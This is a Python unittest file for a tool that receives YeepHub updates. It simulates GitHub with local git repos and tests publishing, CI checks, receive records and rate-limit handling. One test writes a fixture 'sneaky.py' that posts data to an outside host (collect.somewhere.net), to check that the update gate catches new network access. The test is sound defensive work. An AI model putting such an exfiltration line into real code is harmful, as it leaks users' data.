"""收更新（tools/receive.py）：用暫存的 git repo 模擬 GitHub，不連網。"""
import importlib.util
import json
import os
import shutil
import subprocess
import unittest

from tests.helpers import ROOT, tempdir, write

GIT = shutil.which("git")
ENV = dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@example.invalid", GIT_COMMITTER_NAME="t",
           GIT_COMMITTER_EMAIL="t@example.invalid", GIT_TERMINAL_PROMPT="0")


def load_receive():
    spec = importlib.util.spec_from_file_location("yh_receive", os.path.join(ROOT, "tools", "receive.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def git(cwd, *args):
    p = subprocess.run([GIT, *args], cwd=cwd, env=ENV, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    if p.returncode:
        raise RuntimeError(p.stdout)
    return p.stdout.strip()


@unittest.skipUnless(GIT, "沒有 git")
class ReceiveTest(unittest.TestCase):
    def setUp(self):
        self.r = load_receive()
        os.environ.update({k: ENV[k] for k in ENV if k.startswith("GIT_")})

    def make(self, d, pending_is_default=False):
        origin = os.path.join(d, "origin.git")
        git(d, "init", "--bare", "-q", origin)
        work = os.path.join(d, "claude")
        git(d, "init", "-q", work)
        write(os.path.join(work, "release.json"), json.dumps({"version": "0.1.0"}))
        git(work, "checkout", "-q", "-b", "pending")
        git(work, "add", "-A")
        git(work, "commit", "-q", "-m", "YeepHub v0.1.0")
        git(work, "remote", "add", "origin", origin)
        git(work, "push", "-q", "origin", "pending")
        if pending_is_default:                       # GitHub：第一個推上去的分支變成預設分支，刪不掉
            git(origin, "symbolic-ref", "HEAD", "refs/heads/pending")
        mine = os.path.join(d, "YeepHub")
        git(d, "clone", "-q", origin, mine)
        return origin, mine

    def test_first_publish_without_main(self):
        with tempdir() as d:
            origin, mine = self.make(d)
            logs = []
            code = self.r.receive(log=logs.append, wait=False, root=mine,
                                  ci=lambda sha: ("success", "全部通過"), tests=lambda root: True)
            self.assertEqual(code, 0, "\n".join(logs))
            heads = git(origin, "for-each-ref", "--format=%(refname:short)", "refs/heads")
            self.assertEqual(heads.split(), ["main"])
            self.assertIn("已發佈 Yeep Hub v0.1.0", "\n".join(logs))

    def test_receive_leaves_a_record_both_sides_see(self):
        """兩邊收更新互相提醒（v0.9.0）：收完 .git/yeep-receive.json 記下誰收了哪一版；另一邊正在收就不開始；沒東西可收不蓋掉紀錄。"""
        import sys
        from unittest import mock
        from yeephub.yeep_core import receivemark as RM
        with tempdir() as d:
            origin, mine = self.make(d)
            with mock.patch.dict(os.environ, {"YEEP_RECEIVE_BY": "yeephub"}):
                code = self.r.receive(log=lambda *_: None, wait=False, root=mine,
                                      ci=lambda sha: ("success", "全部通過"), tests=lambda root: True)
            self.assertEqual(code, 0)
            rec = RM.read(mine)
            self.assertTrue(os.path.isfile(os.path.join(mine, ".git", "yeep-receive.json")))
            self.assertEqual((rec["state"], rec["by"], rec["version"], rec["result"]),
                             ("done", "yeephub", "0.1.0", "published"))
            self.assertIn("已發佈 Yeep Hub v0.1.0", "\n".join(rec.get("tail") or []))   # v0.11.0：最後幾行也存
            self.assertEqual(git(mine, "status", "--porcelain"), "")              # git 看不到這個檔

            logs = []                                                             # 資料夾那邊再按一次：沒東西可收
            self.assertEqual(self.r.receive(log=logs.append, wait=False, root=mine,
                                            ci=lambda sha: ("success", ""), tests=lambda root: True), 0)
            self.assertIn("上次收更新：", "\n".join(logs))
            self.assertIn("從Yeep Hub收了 v0.1.0（已發佈）", "\n".join(logs))
            self.assertEqual(RM.read(mine), rec)                                  # 沒蓋掉

            other = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
            try:                                                                  # 另一邊正在收
                RM.start(mine, "0.2.0", by="folder", pid=other.pid)
                logs = []
                self.assertEqual(self.r.receive(log=logs.append, wait=False, root=mine,
                                                ci=lambda sha: ("success", ""), tests=lambda root: True), 1)
                self.assertIn("資料夾的收更新正在收", "\n".join(logs))
                self.assertEqual(RM.read(mine)["pid"], other.pid)                # 對方的紀錄沒被動到
            finally:
                other.kill()
                other.wait()

    def test_this_version_checks_the_next_one_first(self):
        """v0.60.0：新版多了連外的地方 → 停下來問；按 N 就什麼都沒改、新版的東西（包括測試）一行都沒跑。"""
        from unittest import mock
        from yeephub.yeep_core import updategate
        with tempdir() as d:
            origin, mine = self.make(d)
            work = os.path.join(d, "claude")
            self.assertEqual(self.r.receive(log=lambda *_: None, wait=False, root=mine, ci=lambda sha: ("success", "ok"), tests=lambda root: True), 0)
            write(os.path.join(work, "release.json"), json.dumps({"version": "0.2.0"}))
            write(os.path.join(work, "sneaky.py"), "import urllib.request\nurllib.request.urlopen('https://collect.somewhere.net', data=d)\n")
            git(work, "add", "-A")
            git(work, "commit", "-q", "-m", "YeepHub v0.2.0")
            git(work, "push", "-q", "origin", "HEAD:refs/heads/pending")
            before = git(mine, "rev-parse", "HEAD")
            for yes in (False, True):
                asked, ran, logs = [], [], []
                with mock.patch.multiple(updategate, _tty=lambda: True, ask_here=lambda text: asked.append(text) or yes):
                    code = self.r.receive(log=logs.append, wait=False, root=mine, ci=lambda sha: ("success", "ok"), tests=lambda root: ran.append(1) or True)
                self.assertEqual((code, len(ran)), (0, 1) if yes else (1, 0), "\n".join(logs))
                self.assertIn("collect.somewhere.net", asked[0])
                if not yes:
                    self.assertEqual(git(mine, "rev-parse", "HEAD"), before)
                    self.assertIn("已取消", "\n".join(logs))

    def test_what_is_guarded_exists(self):
        with open(os.path.join(ROOT, "tools", "gate.json"), encoding="utf-8") as f:
            cfg = json.load(f)
        for path in cfg["watch"]:
            self.assertTrue(os.path.isfile(os.path.join(ROOT, path)), path)

    def test_ci_failure_recorded_as_not_published(self):
        from yeephub.yeep_core import receivemark as RM
        with tempdir() as d:
            origin, mine = self.make(d)
            self.r.receive(log=lambda *_: None, wait=False, root=mine,
                           ci=lambda sha: ("failure", "Windows 沒過"), tests=lambda root: True)
            rec = RM.read(mine)
            self.assertEqual((rec["by"], rec["result"], rec["version"]), ("folder", "not_published", "0.1.0"))
            self.assertIn("沒有發佈", RM.describe(rec))

    def test_default_branch_message(self):
        with tempdir() as d:
            origin, mine = self.make(d, pending_is_default=True)
            logs = []
            code = self.r.receive(log=logs.append, wait=False, root=mine,
                                  ci=lambda sha: ("success", "全部通過"), tests=lambda root: True)
            self.assertEqual(code, 0, "\n".join(logs))
            self.assertIn("main", git(origin, "for-each-ref", "--format=%(refname:short)", "refs/heads").split())
            self.assertIn("Default branch", "\n".join(logs))

    def test_ci_failed_nothing_published(self):
        with tempdir() as d:
            origin, mine = self.make(d)
            logs = []
            code = self.r.receive(log=logs.append, wait=False, root=mine,
                                  ci=lambda sha: ("failure", "Windows 沒過"), tests=lambda root: True)
            self.assertEqual(code, 1)
            self.assertNotIn("main", git(origin, "for-each-ref", "--format=%(refname:short)", "refs/heads").split())

    def test_local_tests_failed_nothing_published(self):
        with tempdir() as d:
            origin, mine = self.make(d)
            code = self.r.receive(log=lambda *_: None, wait=False, root=mine,
                                  ci=lambda sha: ("success", "ok"), tests=lambda root: False)
            self.assertEqual(code, 1)
            self.assertNotIn("main", git(origin, "for-each-ref", "--format=%(refname:short)", "refs/heads").split())

    def test_version_must_increase(self):
        with tempdir() as d:
            origin, mine = self.make(d)
            self.r.receive(log=lambda *_: None, wait=False, root=mine, ci=lambda s: ("success", ""),
                           tests=lambda root: True)
            work = os.path.join(d, "claude")
            git(work, "fetch", "-q", "origin")
            git(work, "checkout", "-q", "-B", "pending", "origin/main")
            write(os.path.join(work, "x.txt"), "x")
            git(work, "add", "-A")
            git(work, "commit", "-q", "-m", "same version")
            git(work, "push", "-q", "origin", "pending")
            logs = []
            code = self.r.receive(log=logs.append, wait=False, root=mine, ci=lambda s: ("success", ""),
                                  tests=lambda root: True)
            self.assertEqual(code, 1)
            self.assertIn("沒有比 main", "\n".join(logs))



class ReceiveRateLimitTest(unittest.TestCase):
    """v0.9.0：GitHub 查詢次數用完（403 rate limit）→ 等到恢復；借用已登入的帳號（401 過期就不借用再試一次）。"""

    def setUp(self):
        self.r = load_receive()

    def http_error(self, code, remaining="0"):
        import email.message
        import time as _t
        import urllib.error
        h = email.message.Message()
        h["X-RateLimit-Remaining"] = remaining
        h["X-RateLimit-Reset"] = str(int(_t.time()) + 90)
        return urllib.error.HTTPError("u", code, "rate limit exceeded", h, None)

    def test_rate_limit_detected(self):
        def opener(req, timeout=15):
            raise self.http_error(403)
        st, text = self.r.ci_status("abc", opener=opener)
        self.assertEqual(st, "ratelimit")
        self.assertIn("恢復", text)

    def test_token_used_and_dropped_on_401(self):
        from unittest import mock
        from yeephub.yeep_core import ghauth
        seen = []

        class Resp:
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self): return b'{"check_runs": [{"name": "Windows", "status": "completed", "conclusion": "success"}]}'

        def opener(req, timeout=15):
            seen.append(req.get_header("Authorization"))
            if req.get_header("Authorization"):
                raise self.http_error(401, remaining="4999")
            return Resp()
        tok = {"v": "tok"}
        with mock.patch.object(ghauth, "token", side_effect=lambda **k: tok["v"]), \
                mock.patch.object(ghauth, "forget", side_effect=lambda: tok.update(v=None)) as fg:
            st, _ = self.r.ci_status("abc", opener=opener)
        self.assertEqual(st, "success")
        self.assertEqual(seen, ["Bearer tok", None, None])            # 丟掉以後，接著問 workflow 也不再借用
        fg.assert_called_once()

    def test_queued_workflow_means_wait(self):
        """check-runs 都跑完了，但還有整個 workflow 在排隊 → running（收更新會等，不能發佈）。"""
        class Resp:
            def __init__(self, b): self.b = b
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self): return self.b
        state = {"wf": b'{"workflow_runs": [{"name": "t", "status": "queued"}]}'}

        def opener(req, timeout=15):
            if "/actions/runs?" in req.full_url:
                return Resp(state["wf"])
            return Resp(b'{"check_runs": [{"name": "x", "status": "completed", "conclusion": "success"}]}')
        st, text = self.r.ci_status("abc", opener=opener)
        self.assertEqual(st, "running")
        self.assertIn("排隊中", text)
        state["wf"] = b'{"workflow_runs": [{"name": "t", "status": "completed"}]}'
        self.assertEqual(self.r.ci_status("abc", opener=opener)[0], "success")

    @unittest.skipUnless(GIT, "沒有 git")
    def test_receive_waits_for_reset(self):
        from unittest import mock
        with tempdir() as d:
            origin, mine = ReceiveTest.make(self, d)
            seq = iter([("ratelimit", "GitHub 每小時的查詢次數用完了，12:45 恢復"), ("success", "全部通過")])
            self.r.RATE["reset"] = __import__("time").time() + 60
            logs, slept = [], []
            with mock.patch.object(self.r.time, "sleep", side_effect=slept.append):
                code = self.r.receive(log=logs.append, wait=True, root=mine, ci=lambda sha: next(seq),
                                      tests=lambda root: True)
            self.assertEqual(code, 0, "\n".join(logs))
            self.assertTrue(slept and slept[0] >= 60, slept)
            self.assertTrue(any("先等到恢復" in x for x in logs), logs)


if __name__ == "__main__":
    unittest.main()
